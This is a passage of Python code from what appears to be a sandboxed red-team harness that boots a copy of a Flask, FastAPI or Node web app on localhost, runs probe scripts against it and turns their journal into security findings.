def _env(sandbox: Path) -> dict:
    return {
        "PATH": os.environ.get("PATH", ""),
        "HOME": str(sandbox),
        "TMPDIR": str(sandbox),
        "PYTHONNOUSERSITE": "1",
        "PYTHONDONTWRITEBYTECODE": "1",
        "TZ": "UTC",
    }


def _entry_candidates(entry_rel: str) -> list[tuple[str, str]]:
    """(sys.path prefix, dotted module) candidates for one entrypoint file.

    Real apps nest their entrypoint (backend/app/main.py, src/pkg/app.py,
    examples/tutorial/flaskr/__init__.py); importing the bare file stem only
    works for apps that live at the repo root, so derive a candidate per
    ancestor directory and let the harness try each until one yields an
    app object. Shallowest module names first.
    """
    p = Path(entry_rel)
    prefixes = [Path(".")] + [Path(*p.parts[:i]) for i in range(1, len(p.parts))]
    is_pkg = p.name == "__init__.py"
    out: list[tuple[str, str]] = []
    for prefix in prefixes:
        try:
            rel = p if str(prefix) == "." else p.relative_to(prefix)
        except ValueError:
            continue
        parts = list(rel.parts)
        mod_parts = parts[:-1] if is_pkg else parts[:-1] + [Path(parts[-1]).stem]
        if not mod_parts or not all(re.fullmatch(r"[A-Za-z_]\w*", seg) for seg in mod_parts):
            continue
        out.append(("" if str(prefix) == "." else prefix.as_posix(), ".".join(mod_parts)))
    out.sort(key=lambda t: (t[1].count("."), t[0]))
    return out


def _attack_python(copy_dir: Path, surface: dict, timeout: float) -> dict:
    (copy_dir / "surface.json").write_text(json.dumps(surface), encoding="utf-8")
    script = copy_dir / ".redteam_probe.py"
    script.write_text(_PY_PROBE, encoding="utf-8")
    modules = sorted({Path(p).stem for p in surface.get("python_entries") or []} |
                     {Path(p).stem for p in copy_dir.glob("*.py")})
    candidates: list[dict] = []
    seen_c: set[tuple[str, str]] = set()
    for entry in surface.get("python_entries") or []:
        for prefix, modname in _entry_candidates(entry):
            if (prefix, modname) in seen_c:
                continue
            seen_c.add((prefix, modname))
            candidates.append({"path": prefix, "module": modname})
            if len(candidates) >= 48:
                break
        if len(candidates) >= 48:
            break
    (copy_dir / "surface.json").write_text(
        json.dumps({**surface,
                    "python_modules": [m for m in modules if re.fullmatch(r"[A-Za-z_]\w*", m)],
                    "python_candidates": candidates}),
        encoding="utf-8")
    started = time.time()
    try:
        proc = subprocess.run(
            [sys.executable, "-I", str(script)], cwd=str(copy_dir),
            env=_env(copy_dir), capture_output=True, text=True, timeout=timeout)
        out = proc.stdout or ""
    except subprocess.TimeoutExpired:
        return {"booted": False, "kind": "python", "journal": [],
                "boot_error": f"sandbox probe exceeded the {timeout:.0f}s budget (app may hang on import)", "seconds": round(time.time() - started, 2)}
    except Exception as exc:  # noqa: BLE001
        return {"booted": False, "kind": "python", "journal": [],
                "boot_error": f"sandbox could not start: {exc}", "seconds": round(time.time() - started, 2)}
    for line in out.splitlines():
        if line.startswith("REDTEAM_JSON:"):
            try:
                data = json.loads(line[len("REDTEAM_JSON:"):])
            except ValueError:
                continue
            data["seconds"] = round(time.time() - started, 2)
            data["booted"] = not bool(data.get("boot_error"))
            return data
    return {"booted": False, "kind": "python", "journal": [],
            "boot_error": "probe produced no journal (import failure?): " + (out.strip().splitlines() or [""])[-1][:200],
            "stderr_tail": (proc.stderr or "")[-400:], "seconds": round(time.time() - started, 2)}


def _attack_node(copy_dir: Path, entry_rel: str, surface: dict, timeout: float) -> dict:
    node = shutil.which("node")
    if not node:
        return {"booted": False, "kind": "node", "journal": [], "boot_error": "node is not available in this sandbox"}
    probe = copy_dir / ".redteam_probe.js"
    probe.write_text(_NODE_PROBE, encoding="utf-8")
    (copy_dir / "surface.json").write_text(json.dumps(surface), encoding="utf-8")
    import socket as _socket
    sock = _socket.socket()
    sock.bind(("127.0.0.1", 0))
    port = sock.getsockname()[1]
    sock.close()
    env = {**_env(copy_dir), "PORT": str(port), "HOST": "127.0.0.1"}
    started = time.time()
    proc = None
    try:
        proc = subprocess.Popen([node, entry_rel], cwd=str(copy_dir), env=env,
                                stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL,
                                start_new_session=True)
        deadline = time.time() + min(12, timeout / 2)
        up = False
        while time.time() < deadline:
            try:
                s = _socket.create_connection(("127.0.0.1", port), timeout=0.5)
                s.close()
                up = True
                break
            except OSError:
                if proc.poll() is not None:
                    break
                time.sleep(0.25)
        if not up:
            return {"booted": False, "kind": "node", "journal": [],
                    "boot_error": "node server did not start listening within 12s (missing dependencies or startup crash)",
                    "seconds": round(time.time() - started, 2)}
        res = subprocess.run([node, str(probe), "surface.json", str(port)], cwd=str(copy_dir),
                             env={**_env(copy_dir)}, capture_output=True, text=True,
                             timeout=max(5, timeout - (time.time() - started)))
        for line in (res.stdout or "").splitlines():
            if line.startswith("REDTEAM_JSON:"):
                data = json.loads(line[len("REDTEAM_JSON:"):])
                data["booted"] = True
                data["seconds"] = round(time.time() - started, 2)
                return data
        return {"booted": False, "kind": "node", "journal": [], "boot_error": "node probe produced no journal",
                "seconds": round(time.time() - started, 2)}
    except subprocess.TimeoutExpired:
        return {"booted": False, "kind": "node", "journal": [],
                "boot_error": f"node attack exceeded the {timeout:.0f}s budget", "seconds": round(time.time() - started, 2)}
    except Exception as exc:  # noqa: BLE001
        return {"booted": False, "kind": "node", "journal": [], "boot_error": f"node sandbox error: {exc}",
                "seconds": round(time.time() - started, 2)}
    finally:
        if proc is not None and proc.poll() is None:
            try:
                os.killpg(os.getpgid(proc.pid), 15)
                proc.wait(timeout=3)
            except Exception:  # noqa: BLE001
                try:
                    proc.kill()
                except Exception:  # noqa: BLE001
                    pass


def attack(root: Path, *, budget: float = BUDGET_S) -> dict:
    """Boot a sandbox copy of the app and attack it. Returns journal + findings."""
    started = time.time()
    surface = attack_surface(root)
    result: dict = {
        "booted": False, "kind": None, "journal": [], "findings": [],
        "surface_routes": surface["routes_found"],
        "seconds": 0.0, "boot_error": "",
    }
    if surface.get("django"):
        result["boot_error"] = "Django project detected — dynamic boot uses WSGI/Flask/FastAPI/Node entrypoints only in this sandbox"
        result["seconds"] = round(time.time() - started, 2)
        return result
    if not surface["python_entries"] and not surface["node_entries"]:
        result["boot_error"] = "no bootable server entrypoint detected (looked for Flask/FastAPI/WSGI app objects and node listen() entries)"
        result["seconds"] = round(time.time() - started, 2)
        return result
    sandbox = Path(tempfile.mkdtemp(prefix="strix-redteam-"))
    try:
        copy_dir = sandbox / "app"
        if not _copy_app(root, copy_dir):
            result["boot_error"] = "app tree too large or unreadable to stage in the sandbox"
            result["seconds"] = round(time.time() - started, 2)
            return result
        if surface["python_entries"]:
            run = _attack_python(copy_dir, surface, budget)
            result["kind"] = "python"
        else:
            run = _attack_node(copy_dir, surface["node_entries"][0], surface, budget)
            result["kind"] = "node"
        journal = (run.get("journal") or [])[:MAX_JOURNAL]
        result.update({
            "booted": bool(run.get("booted")),
            "kind": run.get("kind") or result["kind"],
            "journal": journal,
            "boot_error": run.get("boot_error", ""),
            "stderr_tail": run.get("stderr_tail", ""),
        })
        result["findings"] = _journal_to_findings(journal)
        result["proved"] = sum(1 for j in journal if j.get("verdict") == "proved")
        result["suspected"] = sum(1 for j in journal if j.get("verdict") == "suspected")
    finally:
        shutil.rmtree(sandbox, ignore_errors=True)
    result["seconds"] = round(time.time() - started, 2)
    return result
